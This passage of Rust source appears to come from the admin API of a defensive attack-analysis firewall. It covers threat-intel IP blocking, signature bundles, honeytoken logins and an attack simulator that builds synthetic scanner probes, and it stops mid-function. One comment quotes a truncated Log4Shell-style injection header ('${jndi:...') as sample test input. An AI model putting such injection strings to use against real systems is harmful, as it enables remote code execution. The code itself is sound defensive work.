        "ok": res.error.is_none(),
        "sent": res.sent,
        "events": res.events,
        "buckets": res.buckets,
        "via": res.via,
        "error": res.error,
    })))
}

async fn handle_telegram_test(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: Option<Json<TelegramTestReq>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let req = body.map(|b| b.0).unwrap_or_default();
    let (saved_tok, saved_chat) = state.telegram_creds();
    let bot_token = if !req.bot_token.trim().is_empty() {
        req.bot_token.trim().to_string()
    } else {
        saved_tok
    };
    let chat_id = if !req.chat_id.trim().is_empty() {
        req.chat_id.trim().to_string()
    } else {
        saved_chat
    };
    let api_base = if !req.api_base.trim().is_empty() {
        telegram::normalize_telegram_api_base(&req.api_base)
    } else {
        state.telegram_api_base()
    };
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap_or_else(|_| reqwest::Client::new());
    let text = format!(
        "🛡️ *Attack Analyzer — тест Telegram Bot API*\n• Режим: `{:?}`\n• Узел: `{}`\n• API: `{}`\n• Доставка работает.",
        state.cluster.mode, state.http_addr, api_base
    );
    let via = telegram::send_telegram_with_relay(
        &client,
        &state.cluster,
        &api_base,
        &bot_token,
        &chat_id,
        &text,
    )
    .await
    .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({"error": e}))))?;
    Ok(Json(json!({ "ok": true, "sent": true, "via": via, "api_base": api_base, "chat_id": chat_id })))
}

async fn handle_sigdb_bundle(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let manifest = sigdb::bundle::read_manifest(&state.data_dir);
    let overrides = sigdb::bundle::load_overrides(&state.data_dir);
    let feed_sources = sigdb::bundle::list_feed_sources_status(&state.feeds_dir);
    let ti = sigdb::extra_feeds::load_threat_intel_summary(&state.feeds_dir);
    Ok(Json(json!({
        "bundle_version": state.cluster.bundle_version(),
        "has_prev": sigdb::bundle::has_prev_bundle(&state.data_dir),
        "signed_mode": !state.bundle_sign_key.is_empty(),
        "verify_pubkey_set": !state.bundle_pubkey.is_empty(),
        "overrides_count": overrides.len(),
        "feeds_dir": state.feeds_dir.to_string_lossy(),
        "feed_sources": feed_sources,
        "threat_intel": {
            "feodo_ips": ti.feodo_ips.len(),
            "spamhaus_cidrs": ti.spamhaus_cidrs.len(),
            "neo23x0_c2_audit_ips": ti.neo23x0_c2_audit_ips.len(),
        },
        "manifest": manifest,
    })))
}

async fn handle_get_feeds(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    Ok(Json(json!({
        "feeds_dir": state.feeds_dir.to_string_lossy(),
        "sources": sigdb::bundle::load_feed_sources(&state.feeds_dir),
        "status": sigdb::bundle::list_feed_sources_status(&state.feeds_dir),
    })))
}

async fn handle_put_feeds(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(list): Json<Vec<sigdb::bundle::FeedSourceConfig>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    sigdb::bundle::save_feed_sources(&state.feeds_dir, &list)
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({"error": e}))))?;
    Ok(Json(json!({
        "saved": true,
        "sources": sigdb::bundle::list_feed_sources_status(&state.feeds_dir),
    })))
}

async fn handle_apply_threat_intel(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let ti = sigdb::extra_feeds::load_threat_intel_summary(&state.feeds_dir);
    let dur_secs = 48 * 3600u64; // refreshed daily; avoids stale permanent bans
    let mut feodo_blocked = 0usize;
    let mut spamhaus_blocked = 0usize;
    let mut skipped_whitelist = 0usize;

    for ip in &ti.feodo_ips {
        if state.engine.is_whitelisted_str(ip) || state.cluster.is_registered_agent_ip(ip) {
            skipped_whitelist += 1;
            continue;
        }
        let reason = "Threat Intel: Abuse.ch Feodo Tracker (Live C2)";
        if state.engine.block_target_with_duration(ip, reason, 1, dur_secs) {
            state.cluster.record_ban_delta("add", ip, reason, dur_secs, "server");
            feodo_blocked += 1;
        }
    }
    for cidr in &ti.spamhaus_cidrs {
        if state.engine.is_whitelisted_str(cidr) {
            skipped_whitelist += 1;
            continue;
        }
        let reason = "Threat Intel: Spamhaus DROP (Hijacked/Botnet CIDR)";
        if state.engine.block_target_with_duration(cidr, reason, 1, dur_secs) {
            state.cluster.record_ban_delta("add", cidr, reason, dur_secs, "server");
            spamhaus_blocked += 1;
        }
    }
    state.trigger_broadcast();
    Ok(Json(json!({
        "applied": true,
        "duration_seconds": dur_secs,
        "feodo_blocked": feodo_blocked,
        "spamhaus_blocked": spamhaus_blocked,
        "skipped_whitelist": skipped_whitelist,
        "neo23x0_audit_only_ips": ti.neo23x0_c2_audit_ips.len(),
    })))
}

async fn handle_get_overrides(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let list = sigdb::bundle::load_overrides(&state.data_dir);
    Ok(Json(json!({ "overrides": list })))
}

async fn handle_put_overrides(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(list): Json<Vec<sigdb::bundle::SignatureOverride>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    sigdb::bundle::save_overrides(&state.data_dir, &list)
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({"error": e}))))?;
    let (merged, ver) = sigdb::bundle::load_merged_from_dir(&state.data_dir);
    let count = merged.len();
    state
        .sigdb
        .swap(CompiledSignatureDb::compile(&merged, StackProfile::Generic));
    // Bump version so connected agents automatically pick up updated overrides on next heartbeat
    let ext_rules = std::fs::read(state.data_dir.join("bundle.json"))
        .ok()
        .and_then(|b| serde_json::from_slice::<Vec<sigdb::SignatureDef>>(&b).ok())
        .unwrap_or_default();
    let new_ver = if !ext_rules.is_empty() {
        sigdb::bundle::publish_bundle(&state.data_dir, ext_rules, &state.bundle_sign_key, Vec::new(), true)
            .map(|(m, _)| m.version)
            .unwrap_or(ver)
    } else {
        ver
    };
    state.cluster.set_bundle_version(new_ver.clone());
    state.trigger_broadcast();
    Ok(Json(json!({
        "saved": true,
        "overrides_count": list.len(),
        "bundle_version": new_ver,
        "active_rules": count,
    })))
}

async fn handle_sigdb_reload(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let (merged, ver) = sigdb::bundle::load_merged_from_dir(&state.data_dir);
    let count = merged.len();
    state
        .sigdb
        .swap(CompiledSignatureDb::compile(&merged, StackProfile::Generic));
    state.cluster.set_bundle_version(ver.clone());
    state.trigger_broadcast();
    Ok(Json(json!({
        "reloaded": true,
        "bundle_version": ver,
        "active_rules": count,
    })))
}

async fn handle_sigdb_rollback(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let (manifest, compiled) = sigdb::bundle::rollback_bundle(&state.data_dir)
        .map_err(|e| (StatusCode::BAD_REQUEST, Json(json!({"error": e}))))?;
    let active = compiled.active_count();
    state.sigdb.swap(compiled);
    state.cluster.set_bundle_version(manifest.version.clone());
    state.engine.record_passive_event(Event {
        id: String::new(),
        timestamp: Utc::now(),
        layer: "admin".into(),
        category: "sigdb_rollback".into(),
        severity: "high".into(),
        source_ip: "127.0.0.1".into(),
        source_port: 0,
        target: "sigdb".into(),
        action: "bundle_rolled_back".into(),
        details: format!("Откат бандла сигнатур на {} ({active} правил)", manifest.version),
        payload_hex: String::new(),
        user_agent: String::new(),
    });
    state.trigger_broadcast();
    Ok(Json(json!({
        "rolled_back": true,
        "manifest": manifest,
        "active_rules": active,
    })))
}

async fn handle_sigdb_promote(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let mut manifest = sigdb::bundle::read_manifest(&state.data_dir)
        .ok_or_else(|| (StatusCode::NOT_FOUND, Json(json!({"error": "manifest.json not found"}))))?;
    manifest.canary_promoted = true;
    manifest.canary_agents.clear();
    let mbytes = serde_json::to_vec_pretty(&manifest)
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({"error": e.to_string()}))))?;
    let mp = state.data_dir.join("manifest.json");
    let tmp = state.data_dir.join("manifest.json.tmp");
    std::fs::write(&tmp, &mbytes)
        .and_then(|_| std::fs::rename(&tmp, &mp))
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({"error": e.to_string()}))))?;
    state.cluster.set_canary_agents(Vec::new());
    state.trigger_broadcast();
    Ok(Json(json!({ "promoted": true, "manifest": manifest })))
}

#[derive(Deserialize, Default)]
struct UpdateBundleReq {
    #[serde(default)]
    force: bool,
    #[serde(default)]
    canary_agents: Vec<String>,
}

async fn handle_sigdb_update(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: Option<Json<UpdateBundleReq>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let req = body.map(|b| b.0).unwrap_or_default();
    let manifest = sigdb::bundle::fetch_and_publish_feeds(
        &state.feeds_dir,
        &state.data_dir,
        &state.bundle_sign_key,
        req.canary_agents.clone(),
        req.force,
    )
    .await
    .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, Json(json!({"error": e}))))?;

    let (merged, _) = sigdb::bundle::load_merged_from_dir(&state.data_dir);
    let active = merged.len();
    state
        .sigdb
        .swap(CompiledSignatureDb::compile(&merged, StackProfile::Generic));
    state.cluster.set_canary_agents(req.canary_agents);
    state.cluster.set_bundle_version(manifest.version.clone());

    let msg = format!(
        "Обновление сигнатур {}: +{} / -{}, CISA KEV={}, quarantine={}, enc={}, active={active}",
        manifest.version,
        manifest.delta_added,
        manifest.delta_removed,
        manifest.cisa_kev_count,
        manifest.quarantined_count,
        manifest.encoding,
    );
    state.engine.record_passive_event(Event {
        id: String::new(),
        timestamp: Utc::now(),
        layer: "admin".into(),
        category: "sigdb_update".into(),
        severity: "low".into(),
        source_ip: "127.0.0.1".into(),
        source_port: 0,
        target: "sigdb".into(),
        action: "bundle_updated".into(),
        details: msg,
        payload_hex: String::new(),
        user_agent: String::new(),
    });
    state.trigger_broadcast();
    Ok(Json(json!({ "updated": true, "manifest": manifest, "active_rules": active })))
}

async fn handle_sigdb_stats(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let db = state.sigdb.load();
    Ok(Json(json!({
        "profile": db.profile,
        "stats": db.stats,
    })))
}

#[derive(Deserialize)]
struct SigRulesQuery {
    #[serde(default)]
    q: String,
    #[serde(default)]
    source: String,
    #[serde(default = "default_rules_limit")]
    limit: usize,
}
fn default_rules_limit() -> usize {
    250
}

async fn handle_sigdb_rules(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Query(q): Query<SigRulesQuery>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let db = state.sigdb.load();
    let limit = q.limit.clamp(1, 1000);
    let (matched_total, rules) = db.list_summaries_filtered(&q.q, &q.source, limit);
    Ok(Json(json!({
        "profile": db.profile,
        "count": db.active_count(),
        "matched_total": matched_total,
        "shown": rules.len(),
        "rules": rules,
    })))
}

#[derive(Deserialize)]
struct SigTestReq {
    raw: String,
    #[serde(default)]
    method: String,
}

async fn handle_sigdb_test(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<SigTestReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let raw = req.raw.trim();
    let mut method_str = req.method.trim().to_ascii_uppercase();
    let mut target = raw;
    let mut req_headers = HeaderMap::new();

    // Parse simple "METHOD /path?query Header: Value" input
    let first_line = raw.lines().next().unwrap_or(raw).trim();
    let parts: Vec<&str> = first_line.split_whitespace().collect();
    if parts.len() >= 2
        && matches!(
            parts[0],
            "GET" | "POST" | "PUT" | "DELETE" | "PATCH" | "HEAD" | "OPTIONS" | "CONNECT"
        )
    {
        if method_str.is_empty() {
            method_str = parts[0].to_string();
        }
        target = parts[1];
    }
    if method_str.is_empty() {
        method_str = "GET".into();
    }
    for line in raw.lines().skip(1) {
        if let Some((k, v)) = line.split_once(':') {
            if let (Ok(hn), Ok(hv)) = (
                axum::http::HeaderName::from_bytes(k.trim().to_ascii_lowercase().as_bytes()),
                axum::http::HeaderValue::from_str(v.trim()),
            ) {
                req_headers.insert(hn, hv);
            }
        }
    }
    // Also support inline header tokens like "Next-Action: xxx" or "User-Agent: ${jndi:..."
    for hkey in ["next-action", "x-middleware-subrequest", "user-agent"] {
        if let Some(pos) = raw.to_ascii_lowercase().find(&format!("{hkey}:")) {
            let val = raw[pos + hkey.len() + 1..]
                .lines()
                .next()
                .unwrap_or("")
                .trim();
            if let (Ok(hn), Ok(hv)) = (
                axum::http::HeaderName::from_bytes(hkey.as_bytes()),
                axum::http::HeaderValue::from_str(val),
            ) {
                req_headers.insert(hn, hv);
            }
        }
    }

    let method = method_str
        .parse::<axum::http::Method>()
        .unwrap_or(axum::http::Method::GET);
    let (path, query) = match target.split_once('?') {
        Some((p, q)) => (p.as_bytes(), q.as_bytes()),
        None => (target.as_bytes(), &[][..]),
    };

    let db = state.sigdb.load();
    let mut scratch = NormalizeScratch::with_capacity(256, 256);
    let t0 = Instant::now();
    let hit = db.inspect_raw(&method, path, query, &req_headers, raw.as_bytes(), &mut scratch);
    let latency_us = t0.elapsed().as_nanos() as f64 / 1000.0;

    if let Some(m) = hit {
        Ok(Json(json!({
            "matched": true,
            "latency_us": (latency_us * 100.0).round() / 100.0,
            "sig_id": m.meta.id,
            "name": m.meta.name,
            "cve_ids": m.meta.cve_ids,
            "in_cisa_kev": m.meta.in_cisa_kev,
            "severity": m.meta.severity,
            "mode": m.mode,
            "stage": format!("{:?}", m.stage),
            "source": m.meta.source,
            "active_rules": db.active_count(),
        })))
    } else {
        Ok(Json(json!({
            "matched": false,
            "latency_us": (latency_us * 100.0).round() / 100.0,
            "active_rules": db.active_count(),
        })))
    }
}

async fn handle_log_feed_summary(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let feed = state.log_feed.read().expect("log_feed").clone();
    Ok(Json(serde_json::to_value(feed).unwrap_or(json!({}))))
}

async fn handle_import_log_feed_top(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let feed = {
        let f = state.log_feed.read().expect("log_feed").clone();
        if !f.loaded {
            let candidates = [
                "/var/lib/attack-analyzer/bot-net.ipset.txt",
                "./data/bot-net.ipset.txt",
            ];
            let reloaded = candidates
                .iter()
                .find(|p| std::path::Path::new(p).exists())
                .map(|p| sigdb::feed::load_log_feed(p, &state.engine))
                .unwrap_or_default();
            *state.log_feed.write().expect("log_feed") = reloaded.clone();
            reloaded
        } else {
            f
        }
    };
    if !feed.loaded {
        return Err((
            StatusCode::NOT_FOUND,
            Json(json!({"error": "bot-net.ipset.txt not found on server"})),
        ));
    }

    let mut targets: Vec<String> = Vec::new();
    for s in &feed.top_subnets {
        targets.push(s.cidr.clone());
    }
    for c in &feed.critical_ips {
        targets.push(c.ip.clone());
    }
    let res = state
        .engine
        .block_batch(&targets, "bot-net.ipset.txt import (top /24 + critical CVEs)", 72 * 3600);
    for t in &res.blocked {
        state.cluster.record_ban_delta(
            "add",
            t,
            "bot-net.ipset.txt import",
            72 * 3600,
            "server",
        );
    }

    // Seed representative real events from bot-net.ipset.txt into live feed & critical lane
    for ev in &feed.samples {
        let sev = match ev.severity.as_str() {
            "crit" => "critical",
            "high" => "high",
            "teal" => "low",
            _ => "medium",
        };
        let action = if ev.whitelisted {
            "whitelist_skipped"
        } else {
            "feed_imported"
        };
        state.engine.record_event(
            Event {
                id: String::new(),
                timestamp: Utc::now(),
                layer: "http".into(),
                category: ev.category.clone(),
                severity: sev.into(),
                source_ip: ev.ip.clone(),
                source_port: 0,
                target: ev.tag.clone(),
                action: action.into(),
                details: format!("[{}] {}", feed.source_file, ev.line),
                payload_hex: String::new(),
                user_agent: String::new(),
            },
            false,
        );
    }

    state.trigger_broadcast();
    Ok(Json(json!({
        "imported": true,
        "source_file": feed.source_file,
        "unique_ipv4": feed.unique_ipv4,
        "whitelisted_skipped": feed.whitelisted_skipped,
        "blocked": res.blocked.len(),
        "skipped_whitelisted": res.skipped_whitelisted.len(),
        "seeded_events": feed.samples.len(),
        "latest_ban_seq": state.cluster.latest_seq(),
    })))
}

async fn handle_status(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let snap = state.engine.snapshot();
    Ok(Json(json!({
        "service": "obwg-attack-analyzer",
        "version": VERSION,
        "uptime_seconds": state.started_at.elapsed().as_secs(),
        "http_addr": state.http_addr,
        "udp_addr": state.udp_addr,
        "firewall_enabled": state.firewall_enabled,
        "auth_enabled": !state.admin_token.is_empty(),
        "stats": snap.stats,
    })))
}

async fn handle_get_honeypot(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    Ok(Json(state.collect_honeypot()))
}

#[derive(Deserialize)]
struct UpdateConfigReq {
    #[serde(flatten)]
    cfg: Config,
    #[serde(default)]
    block_duration_seconds: Option<u64>,
    #[serde(default)]
    block_duration_minutes: Option<u64>,
    #[serde(default)]
    admin_chat_id: Option<String>,
    #[serde(default)]
    telegram_bot_token: Option<String>,
    #[serde(default)]
    telegram_api_base: Option<String>,
    #[serde(default)]
    telegram_policy: Option<TelegramNotifyPolicy>,
    #[serde(default)]
    trusted_ips: Option<Vec<String>>,
    #[serde(default)]
    update_trusted_ips: bool,
}

async fn handle_update_config(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<UpdateConfigReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;

    let mut cfg = req.cfg;
    if let Some(sec) = req.block_duration_seconds {
        cfg.block_duration_seconds = normalize_block_duration_seconds(sec);
    } else if let Some(min) = req.block_duration_minutes {
        cfg.block_duration_seconds = if min == 0 {
            0
        } else {
            normalize_block_duration_seconds(min.saturating_mul(60))
        };
    }

    let saved = state.engine.update_config(cfg);
    let _ = state.store.save_config(saved.clone());

    if let Some(base) = req.telegram_api_base {
        let _ = state.store.save_telegram_api_base(base);
    }
    if let Some(policy) = req.telegram_policy {
        let norm = state.engine.set_telegram_policy(policy);
        let _ = state.store.save_telegram_policy(norm);
    }
    if req.admin_chat_id.is_some() || req.telegram_bot_token.is_some() {
        let tok_opt = req
            .telegram_bot_token
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        let chat_opt = req.admin_chat_id.map(|s| s.trim().to_string());
        if tok_opt.is_some() || chat_opt.is_some() {
            let _ = state.store.save_telegram(tok_opt, chat_opt);
        }
    }
    if req.update_trusted_ips || req.trusted_ips.is_some() {
        let ips = req.trusted_ips.unwrap_or_default();
        state.engine.set_trusted_ips(&ips);
        let _ = state.store.save_trusted_ips(ips);
    }

    state.trigger_broadcast();
    Ok(Json(json!({
        "updated": true,
        "config": saved,
        "telegram_policy": state.engine.telegram_policy(),
    })))
}

#[derive(Deserialize)]
struct BlockIPReq {
    ip: String,
    #[serde(default)]
    reason: String,
    #[serde(default)]
    duration_seconds: Option<u64>,
    #[serde(default)]
    duration_minutes: Option<u64>,
}

async fn handle_block_ip(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<BlockIPReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;

    let target_str = req.ip.trim();
    if parse_target(target_str).is_none() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({"error": "Укажите корректный IP-адрес или CIDR для блокировки"})),
        ));
    }
    if state.engine.is_whitelisted_str(target_str) {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({"error": "Этот IP/CIDR входит в список исключений и не может быть заблокирован"})),
        ));
    }

    let reason = if req.reason.trim().is_empty() {
        "Заблокирован администратором вручную".to_string()
    } else {
        req.reason.trim().to_string()
    };

    let dur_sec = if let Some(s) = req.duration_seconds {
        normalize_block_duration_seconds(s)
    } else if let Some(m) = req.duration_minutes {
        if m == 0 {
            0
        } else {
            normalize_block_duration_seconds(m.saturating_mul(60))
        }
    } else {
        state.engine.config().block_duration_seconds
    };

    state
        .engine
        .block_target_with_duration(target_str, &reason, 1, dur_sec);
    state
        .cluster
        .record_ban_delta("add", target_str, &reason, dur_sec, "server");

    let dur_label = if dur_sec == 0 {
        "навсегда (0)".to_string()
    } else {
        format!("на {dur_sec} сек")
    };
    state.engine.record_event(
        Event {
            id: String::new(),
            timestamp: Utc::now(),
            layer: "admin".into(),
            category: "manual_ip_block".into(),
            severity: "high".into(),
            source_ip: target_str.to_string(),
            source_port: 0,
            target: "firewall".into(),
            action: "manual_ban".into(),
            details: format!("Ручная блокировка IP/CIDR {dur_label}: {reason}"),
            payload_hex: String::new(),
            user_agent: String::new(),
        },
        false,
    );

    state.trigger_broadcast();
    Ok(Json(json!({
        "blocked": true,
        "ip": target_str,
        "duration_seconds": dur_sec,
    })))
}

#[derive(Deserialize)]
struct BlockBatchReq {
    targets: Vec<String>,
    #[serde(default)]
    reason: String,
    #[serde(default)]
    duration_seconds: Option<u64>,
}

async fn handle_block_batch(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<BlockBatchReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    if req.targets.is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({"error": "targets list cannot be empty"})),
        ));
    }
    let reason = if req.reason.trim().is_empty() {
        "Пакетная блокировка списком IP/CIDR".to_string()
    } else {
        req.reason.trim().to_string()
    };
    let dur_sec = req
        .duration_seconds
        .map(normalize_block_duration_seconds)
        .unwrap_or_else(|| state.engine.config().block_duration_seconds);

    let mut safe_targets = Vec::with_capacity(req.targets.len());
    let mut skipped_agents = Vec::new();
    for raw in &req.targets {
        let t = raw.trim();
        if !t.is_empty() && state.cluster.is_registered_agent_ip(t) {
            skipped_agents.push(t.to_string());
        } else {
            safe_targets.push(raw.clone());
        }
    }
    let res = state.engine.block_batch(&safe_targets, &reason, dur_sec);
    for t in &res.blocked {
        state
            .cluster
            .record_ban_delta("add", t, &reason, dur_sec, "server");
    }
    let mut skipped_whitelisted = res.skipped_whitelisted;
    skipped_whitelisted.extend(skipped_agents);
    state.trigger_broadcast();
    Ok(Json(json!({
        "blocked": res.blocked,
        "skipped_whitelisted": skipped_whitelisted,
        "invalid": res.invalid,
        "duration_seconds": dur_sec,
    })))
}

async fn handle_unblock_ip(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Path(ip): Path<String>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let decoded = percent_decode_simple(ip.trim());
    if decoded.is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({"error": "IP is required"})),
        ));
    }
    state.engine.unblock_target(&decoded);
    state
        .cluster
        .record_ban_delta("remove", &decoded, "admin unblock", 0, "server");
    state.trigger_broadcast();
    Ok(Json(json!({
        "unblocked": true,
        "ip": decoded,
    })))
}

async fn handle_clear_events(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    state.engine.clear_events();
    state.trigger_broadcast();
    Ok(Json(json!({"cleared": true})))
}

#[derive(Deserialize)]
struct IngestEventReq {
    #[serde(default)]
    layer: String,
    category: String,
    #[serde(default)]
    severity: String,
    #[serde(default)]
    source_ip: String,
    #[serde(default)]
    source_port: u16,
    #[serde(default)]
    target: String,
    #[serde(default)]
    action: String,
    #[serde(default)]
    details: String,
    #[serde(default)]
    user_agent: String,
    #[serde(default)]
    payload_hex: String,
    #[serde(default)]
    instant_ban: bool,
}

async fn handle_ingest_event(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<IngestEventReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    if req.category.trim().is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({"error": "category is required"})),
        ));
    }
    let layer = if req.layer.trim().is_empty() {
        "external".to_string()
    } else {
        req.layer
    };
    let severity = if req.severity.trim().is_empty() {
        "medium".to_string()
    } else {
        req.severity
    };
    let action = if req.action.trim().is_empty() {
        "ingested".to_string()
    } else {
        req.action
    };

    let ev = state.engine.record_event(
        Event {
            id: String::new(),
            timestamp: Utc::now(),
            layer,
            category: req.category,
            severity,
            source_ip: req.source_ip.trim().to_string(),
            source_port: req.source_port,
            target: req.target,
            action,
            details: req.details,
            payload_hex: req.payload_hex,
            user_agent: req.user_agent,
        },
        req.instant_ban,
    );
    let blocked = state.engine.is_blocked_str(&ev.source_ip);
    Ok(Json(json!({
        "recorded": true,
        "event": ev,
        "blocked": blocked,
    })))
}

#[derive(Deserialize)]
struct AuthCheckReq {
    #[serde(default)]
    login: String,
    #[serde(default)]
    source_ip: String,
    #[serde(default)]
    endpoint: String,
    #[serde(default)]
    user_agent: String,
    #[serde(default)]
    failed_password: bool,
}

async fn handle_auth_check(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<AuthCheckReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let ip = if !req.source_ip.trim().is_empty() {
        req.source_ip.trim().to_string()
    } else {
        extract_client_ip(&headers, None)
    };
    let endpoint = if req.endpoint.trim().is_empty() {
        "/api/v1/auth/login".to_string()
    } else {
        req.endpoint.trim().to_string()
    };
    let login_norm = req.login.trim().to_ascii_lowercase();
    let cfg = state.engine.config();

    if cfg.enabled && !login_norm.is_empty() {
        let is_canary = cfg
            .honeytoken_logins
            .iter()
            .any(|tok| tok.trim().to_ascii_lowercase() == login_norm);
        if is_canary {
            let ev = state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "auth".into(),
                    category: "honeytoken_canary_login".into(),
                    severity: "critical".into(),
                    source_ip: ip.clone(),
                    source_port: 0,
                    target: endpoint.clone(),
                    action: "honeytoken_trap_triggered".into(),
                    details: format!(
                        "Попытка входа под ложным Canary-аккаунтом «{}» ({})",
                        req.login, endpoint
                    ),
                    payload_hex: hex::encode(format!("login={}", req.login).as_bytes()),
                    user_agent: req.user_agent,
                },
                true,
            );
            return Ok(Json(json!({
                "honeytoken": true,
                "blocked": state.engine.is_blocked_str(&ip),
                "event": ev,
            })));
        }
    }

    if cfg.enabled && req.failed_password {
        let ev = state.engine.record_event(
            Event {
                id: String::new(),
                timestamp: Utc::now(),
                layer: "auth".into(),
                category: "password_bruteforce".into(),
                severity: "high".into(),
                source_ip: ip.clone(),
                source_port: 0,
                target: endpoint.clone(),
                action: "bruteforce_strike".into(),
                details: format!(
                    "Неудачная попытка подбора пароля для логина «{}» ({})",
                    req.login, endpoint
                ),
                payload_hex: String::new(),
                user_agent: req.user_agent,
            },
            false,
        );
        return Ok(Json(json!({
            "honeytoken": false,
            "blocked": state.engine.is_blocked_str(&ip),
            "event": ev,
        })));
    }

    Ok(Json(json!({
        "honeytoken": false,
        "blocked": state.engine.is_blocked_str(&ip),
    })))
}

#[derive(Deserialize)]
struct SimulateReq {
    scenario: String,
    #[serde(default)]
    source_ip: String,
}

async fn handle_simulate(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<SimulateReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let sim_ip = if req.source_ip.trim().is_empty() {
        "198.51.100.42".to_string()
    } else {
        req.source_ip.trim().to_string()
    };
    let parsed_ip = sim_ip
        .parse::<IpAddr>()
        .unwrap_or_else(|_| IpAddr::V4(std::net::Ipv4Addr::new(185, 220, 101, 42)));

    match req.scenario.as_str() {
        "dpi_probe" | "wireguard_probe" => {
            let mut probe = vec![0u8; 148];
            probe[0..4].copy_from_slice(&1u32.to_le_bytes());
            probe[4..8].copy_from_slice(&[0xde, 0xad, 0xbe, 0xef]);
            probe[8..40].copy_from_slice(b"CENSYS_ACTIVE_DPI_SCANNER_PROBE!");
            let _ = state.engine.inspect_and_deceive_udp(
                &probe,
                Some(SocketAddr::new(parsed_ip, 54321)),
                "unknown_magic",
                "udp/simulator",
            );
        }
        "quic_probe" => {
            let mut probe = vec![0u8; 64];
            probe[0] = 0xc3;
            probe[1..5].copy_from_slice(&0xdead_beefu32.to_be_bytes());
            probe[5] = 8;
            probe[6..14].copy_from_slice(&[1, 2, 3, 4, 5, 6, 7, 8]);
            probe[14] = 8;
            probe[15..23].copy_from_slice(&[9, 10, 11, 12, 13, 14, 15, 16]);
            let _ = state.engine.inspect_and_deceive_udp(
